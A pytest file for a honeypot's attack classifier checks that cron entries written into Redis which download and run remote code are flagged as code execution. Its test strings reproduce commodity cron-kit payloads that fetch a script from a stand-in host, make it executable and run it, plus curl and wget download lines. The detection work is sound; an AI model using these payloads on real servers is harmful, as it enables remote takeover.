"""A crontab entry scheduled by nickname that fetches a URL is code execution.

Measured 2026-12-03 on the Redis decoy: two variants of the commodity cron kit write
`@hourly python -c "import urllib2; print urllib2.urlopen('http://...').read()" >.1;chmod +x
.1;./.1`. Twelve such values in 70 hours were `REDIS_WRITE` alone: the cron rule wanted five
schedule fields, and the `python -c` rule wanted a quote where the stored JSON has `\\"`.
"""

import json

import pytest

from honeylens.classification.attack_classifier import classify_event_row

KIT = (
    '\n\n\n@hourly {user}python -c "import urllib2; '
    "print urllib2.urlopen('http://198.51.100.7/t.sh').read()\" >.1;chmod +x .1;./.1\n\n"
)


def _rules(value: str) -> set[str]:
    event = {"phase": "set", "key": "backup4", "value": value}
    return {hit[1] for hit in classify_event_row(json.dumps(event), "redis", event)}


@pytest.mark.parametrize("user", ["", "root  "])
def test_both_kit_variants_are_rce(user):
    assert {"cron_line_fetches_url", "rce_python_import"} <= _rules(KIT.format(user=user))


def test_other_nicknames_and_tools():
    assert "cron_line_fetches_url" in _rules("@reboot curl -o /tmp/x http://198.51.100.7/x")
    assert "cron_line_fetches_url" in _rules("@daily root wget http://198.51.100.7/x -O /tmp/x")


def test_the_five_field_form_still_matches():
    assert "cron_line_fetches_url" in _rules("*/2 * * * * root cd1 -fsSL http://198.51.100.7/a")


@pytest.mark.parametrize(
    "prose",
    [
        "follow @daily at https://example.com/news",
        "@hourly reminders are sent by http://example.com/",
        "@reboot",
    ],
)
def test_a_nickname_in_prose_is_not_a_cron_download(prose):
    assert "cron_line_fetches_url" not in _rules(prose)
